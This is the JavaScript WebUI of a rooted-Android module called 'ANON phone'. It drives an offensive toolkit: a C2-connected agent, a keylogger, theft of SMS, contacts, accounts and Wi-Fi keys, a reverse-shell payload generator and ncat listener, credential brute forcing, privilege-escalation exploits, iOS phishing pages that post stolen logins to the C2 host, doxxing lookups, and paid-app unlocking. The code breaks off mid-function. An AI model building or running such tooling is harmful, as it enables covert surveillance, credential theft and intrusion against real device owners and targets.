// app.js — KernelSU WebUI for ANON phone build · shell only
// [MAHI68] depth holds. static dissolves. back to the work.
//
// talks to the manager through ksu.exec (KernelSU WebView bridge);
// the manager runs every call as root. no npm import, no builder — plain JS.
//
// no python · no termux: every button runs a mksh script in the module:
//   $MOD/anon/agent.sh        agent loop / --snap / --shot
//   $MOD/anon/keylog.sh       getevent keylogger
//   $MOD/tools/recon.sh       scan / ping / dns / http / banner
//   $MOD/tools/net.sh         conns / arp / iface / rules
//   $MOD/tools/wifi.sh        scan / status / psk
//   $MOD/tools/creds.sh       sms / contacts / calls / accounts / secrets
//   $MOD/tools/payloads.sh    one-liner generator
//   $MOD/tools/hashcrack.sh   identify + wordlist crack
//   $MOD/tools/iosgen.sh      profile / phish / export
//   $MOD/tools/gh.sh          github pack (nmap, httpx, nuclei, sqlite, tcpdump…)
//   $MOD/tools/apps.sh        installed apps manager
//   $MOD/tools/modules.sh     KernelSU/Magisk module manager
//   $MOD/tools/remote.sh      C2 client + ncat shell listener
//   $MOD/tools/brute.sh       credential brute modes
//   $MOD/tools/exploit.sh     privesc recon + adb/mtk-su/zygote
//   $MOD/tools/appmod.sh      paid-app prefs unlock + ReVanced bridge
//   $MOD/tools/revanced.sh    ReVanced presets + KernelSU module builder
//   $MOD/tools/llm.sh         offline llm agent (cmd · explain · on/off)
//   $MOD/tools/osint.sh       BR docs (cpf/cnpj/pis/cnh/titulo/cns/renavam) + osint lookups
//   $MOD/tools/selftest.sh    quick/full/model board
//   $MOD/tools/report.sh      device/security/config report (token masked)
//   $MOD/tools/xposed.sh      Xposed/LSPosed module RE + Xposed-Modules-Repo search
//   $MOD/tools/re.sh          RE: garlic apk/dex -> java/smali, dexdump classes/disasm, readelf elf,
//                             audit/triage/secrets/endpoints/decode/callgraph/native/entropy/scan + presets
//   $MOD/tools/presets.sh     simple/advanced mode, one-tap preset flows, quick looks
//   webroot/style.css         base UI + skins (glass · ios · miuix) + animations

const MOD     = "/data/adb/modules/anon_phone";
const CONF    = "/data/adb/anon.conf";
const LOG     = "/data/local/tmp/anon.log";
const KEYLOG  = "/data/local/tmp/keys.log";
const PIDF    = "/data/local/tmp/anon.pid";
const KPIDF   = "/data/local/tmp/keys.pid";
const DEVF    = "/data/local/tmp/anon.device";

const DEFAULTS = {
  label: "ANON",
  sigil: "depth holds. static dissolves. back to the work.",
  accent: "#4cc9f0",
  poll: "30",
  skin: "glass",
  tag: "",
  mode: "advanced",
  density: "cozy",
  radius: "soft",
  font: "sans",
  fx: "on"
};
const SKINS = ["glass", "ios", "miuix", "amoled", "terminal"];
const LOOKS = {
  ice:    { accent: "#4cc9f0", skin: "glass",    radius: "soft",  font: "sans",  density: "cozy",    fx: "on"  },
  ember:  { accent: "#ff8a3d", skin: "miuix",    radius: "round", font: "sans",  density: "cozy",    fx: "on"  },
  toxic:  { accent: "#7ee787", skin: "terminal", radius: "sharp", font: "mono",  density: "compact", fx: "on"  },
  blood:  { accent: "#ff5c5c", skin: "amoled",   radius: "sharp", font: "sans",  density: "compact", fx: "off" },
  mono:   { accent: "#c9d7e3", skin: "ios",      radius: "soft",  font: "sans",  density: "cozy",    fx: "off" },
  sakura: { accent: "#ff6fa5", skin: "glass",    radius: "round", font: "serif", density: "cozy",    fx: "on"  }
};
const FILE_PRESETS = ["re-unpack", "re-audit", "re-triage", "re-secrets", "re-native", "re-hooks", "re-malware", "re-rop", "axml", "axml-attrs", "mod-audit"];
const QUERY_PRESETS = ["reg-search", "reg-remote", "reg-pull", "lsp-catalog"];

let cbSeq = 0;
let cfgLlm = "1";
let activeSkin = "glass";

function kexec(cmd, options) {
  return new Promise((resolve) => {
    if (typeof ksu === "undefined" || typeof ksu.exec !== "function") {
      resolve({ errno: -1, stdout: "", stderr: "KernelSU WebUI not active" });
      return;
    }
    const name = "anon_cb_" + (++cbSeq);
    window[name] = (errno, stdout, stderr) => {
      delete window[name];
      resolve({ errno, stdout, stderr });
    };
    try {
      ksu.exec(cmd, JSON.stringify(options || {}), name);
    } catch (e) {
      delete window[name];
      resolve({ errno: -1, stdout: "", stderr: String(e) });
    }
  });
}

function b64(s) { return btoa(unescape(encodeURIComponent(s))); }
function sq(s) { return "'" + String(s).replace(/'/g, "'\\''") + "'"; }
function clean(s) { return String(s).replace(/["\\\r\n]/g, ""); }
function esc(s) {
  return String(s).replace(/[&<>"]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]));
}

function toast(msg) {
  try {
    if (typeof ksu !== "undefined" && typeof ksu.toast === "function") ksu.toast(msg);
  } catch (e) { /* manager without toast */ }
}

const $ = (id) => document.getElementById(id);
const out = (text) => { $("out").textContent = text; outFlash(); };
function outFlash() {
  const el = $("out");
  if (!el) return;
  el.classList.remove("fresh");
  requestAnimationFrame(() => el.classList.add("fresh"));
}

function show(res) {
  const s = [res.stdout, res.stderr].filter(Boolean).join("\n").trim();
  out(s || ("[exit " + res.errno + "]"));
}

async function sh(script, args, quiet) {
  const cmd = `sh ${sq(MOD + "/" + script)} ${args || ""}`;
  const r = await kexec(cmd);
  if (!quiet) show(r);
  return r;
}

// ---------------------------------------------------------------------------
// tabs (abas)
// ---------------------------------------------------------------------------
function activate(name) {
  const btn = document.querySelector(`.tabs button[data-tab="${name}"]`);
  if (!btn) return;
  document.querySelectorAll(".tabs button").forEach((b) => b.classList.toggle("on", b === btn));
  document.querySelectorAll(".tab").forEach((p) => p.classList.toggle("on", p.id === "tab-" + name));
  try { localStorage.setItem("anon_tab", name); } catch (e) {}
  window.scrollTo(0, 0);
}

// ---------------------------------------------------------------------------
// status + config
// ---------------------------------------------------------------------------
async function refresh() {
  const probe = [
    `P=$(cat ${PIDF} 2>/dev/null); [ -n "$P" ] && [ -d "/proc/$P" ] && echo up || echo down`,
    `K=$(cat ${KPIDF} 2>/dev/null); [ -n "$K" ] && [ -d "/proc/$K" ] && echo up || echo down`,
    `id -u`,
    `cat ${DEVF} 2>/dev/null || echo -`,
    `grep ANON_C2_URL ${CONF} 2>/dev/null | sed 's/.*=//; s/"//g' || true`
  ].join("; echo '|' ; ");
  const r = await kexec(probe);
  const lines = (r.stdout || "").split(/\|/).map((x) => x.trim());

  setv("st-agent", lines[0] || "?", lines[0] === "up");
  setv("st-key", lines[1] || "?", lines[1] === "up");
  $("st-root").textContent = lines[2] || "?";
  $("st-device").textContent = lines[3] || "—";
  $("st-c2").textContent = lines[4] || "not set";
}

function setv(id, text, ok) {
  const el = $(id);
  el.textContent = text;
  el.className = "v " + (ok ? "ok" : "bad");
}

// ---------------------------------------------------------------------------
// personalization (theme)
// ---------------------------------------------------------------------------
function storedPref(key, def) {
  try { return localStorage.getItem(key) || def; } catch (e) { return def; }
}

function currentTheme() {
  return {
    accent: $("p-accent").value.trim() || DEFAULTS.accent,
    label: $("p-label").value.trim() || DEFAULTS.label,
    sigil: $("p-sigil").value.trim() || DEFAULTS.sigil,
    poll: $("p-poll").value.trim() || DEFAULTS.poll,
    skin: activeSkin,
    tag: $("p-tag") ? $("p-tag").value.trim() : "",
    mode: $("p-mode") ? $("p-mode").value : DEFAULTS.mode,
    density: $("p-density") ? $("p-density").value : DEFAULTS.density,
    radius: $("p-radius") ? $("p-radius").value : DEFAULTS.radius,
    font: $("p-font") ? $("p-font").value : DEFAULTS.font,
    fx: $("p-fx") ? $("p-fx").value : DEFAULTS.fx
  };
}

function validOpt(v, list, def) { return list.indexOf(v) >= 0 ? v : def; }

function applyPrefs(p, persist) {
  const d = document.documentElement;
  const mode = validOpt(p.mode, ["simple", "advanced"], DEFAULTS.mode);
  const density = validOpt(p.density, ["cozy", "compact"], DEFAULTS.density);
  const radius = validOpt(p.radius, ["soft", "round", "sharp"], DEFAULTS.radius);
  const font = validOpt(p.font, ["sans", "mono", "serif"], DEFAULTS.font);
  const fx = validOpt(p.fx, ["on", "off"], DEFAULTS.fx);
  d.dataset.mode = mode;
  d.dataset.density = density;
  d.dataset.radius = radius;
  d.dataset.font = font;
  d.dataset.fx = fx;
  const mt = $("mode-toggle");
  if (mt) { mt.textContent = mode; mt.classList.toggle("simple", mode === "simple"); }
  const sel = { "p-mode": mode, "p-density": density, "p-radius": radius, "p-font": font, "p-fx": fx };
  Object.keys(sel).forEach((id) => { const el = $(id); if (el) el.value = sel[id]; });
  const tg = $("h-tag");
  if (tg) tg.textContent = p.tag || "";
  if (persist) {
    try {
      localStorage.setItem("anon_mode", mode);
      localStorage.setItem("anon_density", density);
      localStorage.setItem("anon_radius", radius);
      localStorage.setItem("anon_font", font);
      localStorage.setItem("anon_fx", fx);
      localStorage.setItem("anon_tag", p.tag || "");
    } catch (e) {}
  }
}

function applyTheme(t) {
  document.documentElement.style.setProperty("--accent", t.accent);
  $("h-label").textContent = t.label;
  $("h-sigil").textContent = t.sigil;
  const tg = $("h-tag");
  if (tg) tg.textContent = t.tag || "";
}

function syncThemeInputs(t) {
  $("p-label").value = t.label;
  $("p-sigil").value = t.sigil;
  $("p-accent").value = t.accent;
  $("p-poll").value = t.poll;
  if ($("p-tag")) $("p-tag").value = t.tag || "";
  if (/^#[0-9a-fA-F]{6}$/.test(t.accent)) $("p-picker").value = t.accent;
  ["mode", "density", "radius", "font", "fx"].forEach((k) => {
    const el = $("p-" + k);
    if (el && t[k]) el.value = t[k];
  });
}

function ensureVisibleTab() {
  if (document.documentElement.dataset.mode !== "simple") return;
  const on = document.querySelector(".tab.on");
  if (!on) return;
  const name = on.id.replace(/^tab-/, "");
  const btn = document.querySelector(`.tabs button[data-tab="${name}"]`);
  if (btn && btn.dataset.lvl === "adv") activate("home");
}

function validSkin(name) { return SKINS.indexOf(name) >= 0 ? name : DEFAULTS.skin; }

function applySkin(name, persist) {
  activeSkin = validSkin(name);
  document.documentElement.dataset.skin = activeSkin;
  document.querySelectorAll(".skinbtn").forEach((b) => {
    b.classList.toggle("on", b.dataset.skin === activeSkin);
  });
  if (persist) {
    try { localStorage.setItem("anon_skin", activeSkin); } catch (e) {}
  }
}

async function loadConfig() {
  const r = await kexec(`cat ${CONF} 2>/dev/null || true`);
  const s = r.stdout || "";
  const val = (name) => {
    const re = new RegExp("ANON_" + name + '="?([^"\\n]*)"?');
    const m = s.match(re);
    return m ? m[1] : "";
  };

  let url = val("C2_URL");
  if (url) {
    url = url.replace(/^https?:\/\//i, "").replace(/\/+$/, "");
    $("cfg-host").value = url;
  }
  const tok = val("TOKEN");
  if (tok) $("cfg-token").value = tok;

  const theme = {
    accent: val("ACCENT") || DEFAULTS.accent,
    label: val("LABEL") || DEFAULTS.label,
    sigil: val("SIGIL") || DEFAULTS.sigil,
    poll: val("POLL") || DEFAULTS.poll,
    skin: val("SKIN") || storedPref("anon_skin", DEFAULTS.skin),
    tag: val("TAG") || storedPref("anon_tag", DEFAULTS.tag),
    mode: val("MODE") || storedPref("anon_mode", DEFAULTS.mode),
    density: val("DENSITY") || storedPref("anon_density", DEFAULTS.density),
    radius: val("RADIUS") || storedPref("anon_radius", DEFAULTS.radius),
    font: val("FONT") || storedPref("anon_font", DEFAULTS.font),
    fx: val("FX") || storedPref("anon_fx", DEFAULTS.fx)
  };
  syncThemeInputs(theme);
  applyTheme(theme);
  applySkin(theme.skin);
  applyPrefs(theme, true);
  ensureVisibleTab();

  cfgLlm = val("LLM") === "0" ? "0" : "1";
  llmBadge();
}

async function writeConfig(showMsg) {
  let hostRaw = $("cfg-host").value.trim().replace(/^https?:\/\//i, "").replace(/\/+$/, "");
  let url = "";
  if (hostRaw) {
    const parts = hostRaw.split("/");
    let hostport = parts.shift();
    const rest = parts.length ? "/" + parts.join("/") : "";
    if (!/:\d+$/.test(hostport)) hostport += ":8080";
    url = "http://" + hostport + rest;
  }
  const tok = clean($("cfg-token").value.trim());
  const t = currentTheme();
  let poll = parseInt(t.poll, 10);
  if (!Number.isFinite(poll) || poll < 5 || poll > 3600) poll = 30;
  const body = [];
  if (url) body.push(`export ANON_C2_URL="${clean(url)}"`);
  if (tok) body.push(`export ANON_TOKEN="${tok}"`);
  body.push(
    `export ANON_LABEL="${clean(t.label)}"`,
    `export ANON_SIGIL="${clean(t.sigil)}"`,
    `export ANON_TAG="${clean(t.tag)}"`,
    `export ANON_ACCENT="${clean(t.accent)}"`,
    `export ANON_POLL=${poll}`,
    `export ANON_SKIN="${clean(t.skin)}"`,
    `export ANON_MODE="${clean(t.mode)}"`,
    `export ANON_DENSITY="${clean(t.density)}"`,
    `export ANON_RADIUS="${clean(t.radius)}"`,
    `export ANON_FONT="${clean(t.font)}"`,
    `export ANON_FX="${clean(t.fx)}"`,
    `export ANON_LLM=${cfgLlm === "0" ? 0 : 1}`,
    ""
  );
  const text = body.join("\n");
  const r = await kexec(`echo '${b64(text)}' | base64 -d > ${CONF} && chmod 644 ${CONF}`);
  applyTheme({ accent: clean(t.accent), label: clean(t.label), sigil: clean(t.sigil), tag: clean(t.tag) });
  applySkin(t.skin, true);
  applyPrefs(t, true);
  if (showMsg) {
    show(r.errno === 0
      ? `[MAHI68] saved ${CONF}\n${text.trim()}`
      : ("[MAHI68] save failed: " + (r.stderr || r.errno)));
  }
  toast(r.errno === 0 ? "saved" : "save failed");
  refresh();
}

async function saveConfig() { await writeConfig(true); }

function presetTheme(accent) {
  $("p-accent").value = accent;
  if (/^#[0-9a-fA-F]{6}$/.test(accent)) $("p-picker").value = accent;
  applyTheme(currentTheme());
}

function resetTheme() {
  const t = Object.assign({}, DEFAULTS);
  syncThemeInputs(t);
  applyTheme(t);
  applySkin(t.skin, true);
  applyPrefs(t, true);
  ensureVisibleTab();
}

function applyLook(name) {
  const l = LOOKS[name];
  if (!l) return;
  const t = currentTheme();
  Object.keys(l).forEach((k) => { t[k] = l[k]; });
  syncThemeInputs(t);
  applyTheme(t);
  applySkin(t.skin, true);
  applyPrefs(t, true);
  toast("look: " + name);
}

async function runPreset(name) {
  const f = $("pr-file") ? $("pr-file").value.trim() : "";
  const q = $("pr-q") ? $("pr-q").value.trim() : "";
  let args = "";
  if (FILE_PRESETS.indexOf(name) >= 0) {
    if (!f) { toast("file path empty"); return; }
    args = sq(f);
  } else if (QUERY_PRESETS.indexOf(name) >= 0) {
    if (!q && name !== "reg-search" && name !== "lsp-catalog") { toast("query / id empty"); return; }
    if (q) args = sq(q);
  } else if (name === "pcap") {
    if (!f) { toast("pcap path empty"); return; }
    args = sq(f) + (q ? " 12 " + sq(q) : "");
  }
  await sh("tools/presets.sh", `run ${sq(name)}${args ? " " + args : ""}`);
}

async function genReport() {
  await sh("tools/report.sh");
}

// ---------------------------------------------------------------------------
// agent
// ---------------------------------------------------------------------------
async function startAgent() {
  const cmd =
    `P=$(cat ${PIDF} 2>/dev/null); [ -n "$P" ] && kill "$P" 2>/dev/null; rm -f ${PIDF}; sleep 0.3; ` +
    `nohup sh ${sq(MOD + "/anon/agent.sh")} >> ${LOG} 2>&1 < /dev/null & ` +
    `echo $! > ${PIDF}; sleep 1; ` +
    `P=$(cat ${PIDF}); [ -d "/proc/$P" ] && echo "[MAHI68] agent up pid=$P" || echo "[MAHI68] agent down"`;
  show(await kexec(cmd));
  refresh();
}

async function stopAgent() {
  show(await kexec(
    `P=$(cat ${PIDF} 2>/dev/null); [ -n "$P" ] && kill "$P" 2>/dev/null; rm -f ${PIDF}; echo "[MAHI68] stopped"`
  ));
  refresh();
}

async function restartAgent() { await startAgent(); }

async function collectNow() { await sh("anon/agent.sh", "--snap"); }
async function shotNow()    { await sh("anon/agent.sh", "--shot"); }

async function keylogToggle() {
  const r = await kexec(`K=$(cat ${KPIDF} 2>/dev/null); [ -n "$K" ] && [ -d "/proc/$K" ] && echo up || echo down`);
  if (r.stdout.trim() === "up") {
    show(await kexec(`K=$(cat ${KPIDF} 2>/dev/null); [ -n "$K" ] && kill "$K" 2>/dev/null; rm -f ${KPIDF}; echo "[MAHI68] keylogger off"`));
  } else {
    const cmd =
      `nohup sh ${sq(MOD + "/anon/keylog.sh")} >> ${KEYLOG} 2>&1 < /dev/null & ` +
      `echo $! > ${KPIDF}; sleep 0.5; ` +
      `K=$(cat ${KPIDF}); [ -d "/proc/$K" ] && echo "[MAHI68] keylogger on" || echo "[MAHI68] keylogger failed"`;
    show(await kexec(cmd));
  }
  refresh();
}

async function showLog() {
  show(await kexec(`tail -n 100 ${LOG} 2>/dev/null || echo "(no log yet)"`));
}

async function runCmd() {
  const c = $("cmd").value.trim();
  if (!c) return;
  show(await kexec(c));
}

// ---------------------------------------------------------------------------
// tools · recon / net
// ---------------------------------------------------------------------------
async function tScan() {
  const h = $("t-host").value.trim(); if (!h) return;
  const p = $("t-ports").value.trim() || "22,80,443";
  out("[MAHI68] scan " + h + " …");
  await sh("tools/recon.sh", `scan ${sq(h)} ${sq(p)}`);
}
async function tPing() {
  const h = $("t-host").value.trim(); if (!h) return;
  out("[MAHI68] ping " + h + " …");
  await sh("tools/recon.sh", `ping ${sq(h)}`);
}
async function tDns() {
  const h = $("t-host").value.trim(); if (!h) return;
  const dom = h.replace(/^https?:\/\//, "").split("/")[0];
  await sh("tools/recon.sh", `dns ${sq(dom)}`);
}
async function tHttp() {
  const h = $("t-host").value.trim(); if (!h) return;
  const u = /^https?:\/\//.test(h) ? h : ("http://" + h);
  await sh("tools/recon.sh", `http ${sq(u)}`);
}
async function tBanner() {
  const h = $("t-host").value.trim(); if (!h) return;
  const p = ($("t-ports").value.trim().split(",")[0] || "80").trim();
  await sh("tools/recon.sh", `banner ${sq(h)} ${sq(p)}`);
}
async function tNet(sub) { await sh("tools/net.sh", sub); }

// ---------------------------------------------------------------------------
// tools · wifi / creds / payload / hash
// ---------------------------------------------------------------------------
async function tWifi(sub) { await sh("tools/wifi.sh", sub); }
async function tCreds(sub) { await sh("tools/creds.sh", sub); }

async function tGen() {
  const type = $("t-ptype").value;
  const lh = $("t-lhost").value.trim() || "192.168.1.20";
  const lp = $("t-lport").value.trim() || "4444";
  await sh("tools/payloads.sh", `${type} ${sq(lh)} ${sq(lp)}`);
}

async function tCrack() {
  const h = $("t-hash").value.trim(); if (!h) return;
  const wl = $("t-wordlist").value.trim();
  await sh("tools/hashcrack.sh", wl ? `${sq(h)} ${sq(wl)}` : sq(h));
}
async function tHashId() {
  const h = $("t-hash").value.trim(); if (!h) return;
  await sh("tools/hashcrack.sh", `--id ${sq(h)}`);
}

// ---------------------------------------------------------------------------
// tools · ios
// ---------------------------------------------------------------------------
async function iosProfile() {
  const type = $("i-type").value;
  const mdm  = $("i-mdm").value.trim() || "https://mdm.example.net/enroll";
  const mail = $("i-mail").value.trim();
  const vpn  = $("i-vpn").value.trim();
  const clip = $("i-clip").value.trim();
  const ca   = $("i-ca").value.trim();
  const ssid = $("i-ssid").value.trim();
  const wpass = $("i-wpass").value.trim();
  const label = $("i-label").value.trim();
  const org  = $("i-org").value.trim();
  let args = `profile --type ${sq(type)} --mdm ${sq(mdm)} --out ${sq("/sdcard/Download/anon-ios.mobileconfig")}`;
  if (mail)  args += ` --mail ${sq(mail)}`;
  if (vpn)   args += ` --vpn ${sq(vpn)}`;
  if (clip)  args += ` --clip ${sq(clip)}`;
  if (ca)    args += ` --ca ${sq(ca)}`;
  if (ssid)  args += ` --ssid ${sq(ssid)}`;
  if (wpass) args += ` --wpass ${sq(wpass)}`;
  if (label) args += ` --label ${sq(label)}`;
  if (org)   args += ` --org ${sq(org)}`;
  await sh("tools/iosgen.sh", args);
}

async function iosPhish() {
  const type = $("i-ptype").value;
  const post = $("i-post").value.trim() || "https://collect.example.net/save";
  await sh("tools/iosgen.sh", `phish --type ${sq(type)} --post ${sq(post)} --out ${sq("/sdcard/Download/ios-phish")}`);
}

async function iosExport() {
  await sh("tools/iosgen.sh", `export --out ${sq("/sdcard/Download/anon-ios-src")}`);
}

function iosC2Fill() {
  let h = $("cfg-host").value.trim().replace(/^https?:\/\//i, "").replace(/\/+$/, "");
  if (!h) { toast("set C2 host on home first"); return; }
  if (!/:\d+$/.test(h.split("/")[0])) h += ":8080";
  $("i-post").value = "http://" + h + "/ios/creds";
  toast("post url filled");
}

async function fxTweak() {
  let args = "tweak";
  const b = $("fx-bundle").value.trim();
  if (b) args += ` --bundle ${sq(b)}`;
  const sc = $("fx-scheme").value;
  if (sc) args += ` --scheme ${sq(sc)}`;
  if ($("fx-ipa").value.trim()) { toast("tweak ignores the ipa field"); }
  await sh("tools/flex.sh", args);
}

async function fxApp() {
  await sh("tools/flex.sh", "app");
}

async function fxInject() {
  let args = "inject";
  const ipa = $("fx-ipa").value.trim();
  if (ipa) args += ` ${sq(ipa)}`;
  const d = $("fx-dylib").value.trim();
  if (d) args += ` --dylib ${sq(d)}`;
  const b = $("fx-bundle").value.trim();
  if (b) args += ` --bundle ${sq(b)}`;
  await sh("tools/flex.sh", args);
}

async function fxRun(sub) {
  await sh("tools/flex.sh", sub);
}

async function iosGrab(sub) {
  let args = sub;
  if (sub === "serve") {
    const port = ($("ig-port") && $("ig-port").value.trim()) || "8089";
    args = "serve " + port;
  }
  await sh("tools/iosgrab.sh", args);
}

// ---------------------------------------------------------------------------
// tools · dorks + doxxing (tools/dorks.sh)
// ---------------------------------------------------------------------------
function dorkArgs() {
  const target = $("d-target") ? $("d-target").value.trim() : "";
  if (!target) { toast("alvo vazio"); return null; }
  const type = $("d-type") ? $("d-type").value : "auto";
  return { target, type };
}

async function dorksGen(withAi) {
  const a = dorkArgs(); if (!a) return;
  await sh("tools/dorks.sh", `gen ${sq(a.type)} ${sq(a.target)}${withAi ? " --ai" : ""}`);
}

async function dorksSearch() {
  const a = dorkArgs(); if (!a) return;
  await sh("tools/dorks.sh", `search ${sq(a.target)} --n 8`);
}

async function dorksOpen() {
  const a = dorkArgs(); if (!a) return;
  await sh("tools/dorks.sh", `open ${sq(a.target)}`);
}

async function dorksDoxx(withOpen) {
  const a = dorkArgs(); if (!a) return;
  await sh("tools/dorks.sh", `doxx ${sq(a.target)} --type ${sq(a.type)}${withOpen ? " --open" : ""}`);
}

// ---------------------------------------------------------------------------
// tools · github pack (tools/gh.sh → tools/bin/*)
// ---------------------------------------------------------------------------
async function gHost() { return $("g-host").value.trim(); }
async function gRun(args) { await sh("tools/gh.sh", args); }

async function gNmap() {
  const h = await gHost(); if (!h) return;
  const p = $("g-ports").value.trim() || "22,80,443";
  out("[MAHI68] nmap " + h + " …");
  gRun(`nmap ${sq(h)} ${sq(p)}`);
}
async function gHttpx() {
  const h = await gHost(); if (!h) return;
  gRun(`httpx ${sq(h)}`);
}
async function gCurl() {
  const h = await gHost(); if (!h) return;
  gRun(`curl ${sq(h)}`);
}
async function gGobuster() {
  const h = await gHost(); if (!h) return;
  gRun(`gobuster ${sq(h)}`);
}
async function gFfuf() {
  const h = await gHost(); if (!h) return;
  gRun(`ffuf ${sq(h)}`);
}
async function gKatana() {
  const h = await gHost(); if (!h) return;
  gRun(`katana ${sq(h)}`);
}
async function gNuclei() {
  const h = await gHost(); if (!h) return;
  out("[MAHI68] nuclei " + h + " …");
  gRun(`nuclei ${sq(h)}`);
}
async function gTemplates() { gRun("templates"); }
async function gSubfinder() {
  const h = await gHost(); if (!h) return;
  const dom = h.replace(/^https?:\/\//, "").split("/")[0];
  gRun(`subfinder ${sq(dom)}`);
}
async function gDnsx() {
  const h = await gHost(); if (!h) return;
  const dom = h.replace(/^https?:\/\//, "").split("/")[0];
  gRun(`dnsx ${sq(dom)}`);
}
async function gGobusterDns() {
  const h = await gHost(); if (!h) return;
  const dom = h.replace(/^https?:\/\//, "").split("/")[0];
  gRun(`gobuster-dns ${sq(dom)}`);
}
async function gList() { gRun("list"); }

async function gSqlite() {
  const db = $("g-db").value.trim();
  const sql = $("g-sql").value.trim() || ".tables";
  if (!db) { toast("db path empty"); return; }
  gRun(`sqlite ${sq(db)} ${sq(sql)}`);
}

async function gTcdOn() {
  const iface = $("g-iface").value.trim() || "wlan0";
  gRun(`tcpdump-on ${sq(iface)}`);
}
async function gTcdOff() { gRun("tcpdump-off"); }
async function gTcdLog() { gRun("tcpdump-log"); }

// ---------------------------------------------------------------------------
// apps manager
// ---------------------------------------------------------------------------
function aPkg() { return $("a-pkg").value.trim(); }
async function aRun(args) { await sh("tools/apps.sh", args); }
async function aNeed(sub) {
  const p = aPkg(); if (!p) { toast("package empty"); return; }
  aRun(`${sub} ${sq(p)}`);
}
async function aList(mode) { aRun(mode); }
async function aSearch() {
  const p = aPkg(); if (!p) { toast("search term empty"); return; }
  aRun(`search ${sq(p)}`);
}
async function aInstall() {
  const f = $("a-apk").value.trim(); if (!f) { toast("apk path empty"); return; }
  aRun(`install ${sq(f)}`);
}

// ---------------------------------------------------------------------------
// appmod (paid unlock + revanced)
// ---------------------------------------------------------------------------
function amPkg() { return $("am-pkg").value.trim(); }
async function amRun(args) { await sh("tools/appmod.sh", args); }
async function amNeed(sub) {
  const p = amPkg(); if (!p) { toast("package empty"); return; }
  amRun(`${sub} ${sq(p)}`);
}
async function amBadging() {
  const f = $("am-apk").value.trim(); if (!f) { toast("apk path empty"); return; }
  amRun(`badging ${sq(f)}`);
}
async function amPerms() {
  const f = $("am-apk").value.trim(); if (!f) { toast("apk path empty"); return; }
  amRun(`permissions ${sq(f)}`);
}
async function amZipalign() {
  const i = $("am-zin").value.trim(), o = $("am-zout").value.trim();
  if (!i || !o) { toast("in/out apk empty"); return; }
  amRun(`zipalign ${sq(i)} ${sq(o)}`);
}

// ---------------------------------------------------------------------------
// brute
// ---------------------------------------------------------------------------
async function bWordlists() { await sh("tools/brute.sh", "wordlists"); }

async function bStart() {
  const mode = $("b-mode").value;
  const target = $("b-target").value.trim();
  if (!target) { toast("target empty"); return; }
  const ul = $("b-ul").value.trim();
  const pl = $("b-pl").value.trim();
  const jobs = $("b-jobs").value.trim() || "16";
  let args = "";

  if (mode === "http-basic") {
    args = `http-basic ${sq(target)}`;
    if (pl && !ul) { toast("give userlist before passlist"); return; }
    if (ul) args += ` ${sq(ul)}`;
    if (pl) args += ` ${sq(pl)}`;
  } else if (mode === "http-form") {
    const uf = $("b-uf").value.trim(), pf = $("b-pf").value.trim(), fail = $("b-fail").value.trim();
    if (!uf || !pf || !fail) { toast("user/pass field + failmarker required"); return; }
    args = `http-form ${sq(target)} ${sq(uf)} ${sq(pf)} ${sq(fail)}`;
    if (ul) args += ` ${sq(ul)}`;
    if (pl) args += ` ${sq(pl)}`;
  } else if (mode === "redis") {
    const port = $("b-port").value.trim() || "6379";
    args = `redis ${sq(target)} ${sq(port)}`;
    if (pl) args += ` ${sq(pl)}`;
  } else {
    const defPort = { ftp: "21", sftp: "22", imap: "143", pop3: "110" }[mode];
    const port = $("b-port").value.trim() || defPort;
    args = `${mode} ${sq(target)} ${sq(port)}`;
    if (ul) args += ` ${sq(ul)}`;
    if (pl) args += ` ${sq(pl)}`;
  }

  out(`[MAHI68] brute ${mode} ${target} jobs=${jobs} …`);
  const cmd = `ANON_JOBS=${sq(jobs)} sh ${sq(MOD + "/tools/brute.sh")} ${args}`;
  show(await kexec(cmd));
}

// ---------------------------------------------------------------------------
// remote (C2 client + ncat)
// ---------------------------------------------------------------------------
async function rRun(args) { await sh("tools/remote.sh", args); }
async function rQueue() {
  const c = $("r-cmd").value.trim(); if (!c) { toast("command empty"); return; }
  const d = $("r-device").value.trim();
  rRun(`queue ${sq(c)}` + (d ? ` ${sq(d)}` : ""));
}
async function rQuick(c) { rRun(`queue ${sq(c)}` + (($("r-device").value.trim()) ? ` ${sq($("r-device").value.trim())}` : "")); }
async function rListen() {
  const p = $("r-port").value.trim() || "4444";
  rRun(`listen ${sq(p)}`);
}
async function rConnect() {
  const h = $("r-rhost").value.trim(), p = $("r-rport").value.trim() || "4444";
  if (!h) { toast("connect host empty"); return; }
  rRun(`connect ${sq(h)} ${sq(p)}`);
}

// ---------------------------------------------------------------------------
// exploit
// ---------------------------------------------------------------------------
async function eRun(args) { await sh("tools/exploit.sh", args); }
function eSerial() {
  const s = $("e-serial").value.trim();
  return s ? `--serial ${sq(s)}` : "";
}
async function eConnect() {
  const h = $("e-connhost").value.trim(); if (!h) { toast("host:port empty"); return; }
  eRun(`connect ${sq(h)}`);
}
async function eShell() {
  const c = $("e-shellcmd").value.trim(); if (!c) { toast("shell command empty"); return; }
  eRun(`shell ${sq(c)}`);
}
async function eMtk() {
  const s = $("e-serial").value.trim();
  eRun(`mtk` + (s ? ` ${sq(s)}` : ""));
}
async function eZygote(forceVer) {
  const s = $("e-serial").value.trim();
  const inv = $("e-invoke").value.trim();
  let args = "zygote";
  if (s) args += ` --serial ${sq(s)}`;
  if (inv) args += ` --invoke ${sq(inv)}`;
  if (forceVer) args += ` --v${forceVer}`;
  eRun(args);
}

// ---------------------------------------------------------------------------
// llm (offline focused agent: 2 functions, on/off)
// ---------------------------------------------------------------------------
function llmBadge() {
  const on = cfgLlm !== "0";
  const el = $("llm-state");
  if (el) {
    el.textContent = on ? "on" : "off";
    el.className = "v " + (on ? "ok" : "bad");
  }
  const b = $("llm-toggle");
  if (b) {
    b.classList.toggle("on", on);
    b.setAttribute("aria-checked", on ? "true" : "false");
  }
}

async function llmRefresh() {
  const r = await kexec(`cat ${CONF} 2>/dev/null || true`);
  const s = r.stdout || "";
  const m = s.match(/ANON_LLM=["']?([01])/);
  cfgLlm = (m && m[1] === "0") ? "0" : "1";
  llmBadge();
}

async function llmToggle() {
  const r = await sh("tools/llm.sh", "toggle");
  const s = r.stdout || "";
  if (/offline llm on/.test(s)) cfgLlm = "1";
  else if (/offline llm off/.test(s)) cfgLlm = "0";
  else await llmRefresh();
  llmBadge();
}

async function llmStatus() {
  await sh("tools/llm.sh", "status");
  await llmRefresh();
}

async function llmCmd() {
  const req = $("llm-req").value.trim();
  if (!req) { toast("task empty"); return; }
  out("[MAHI68] offline llm · cmd …");
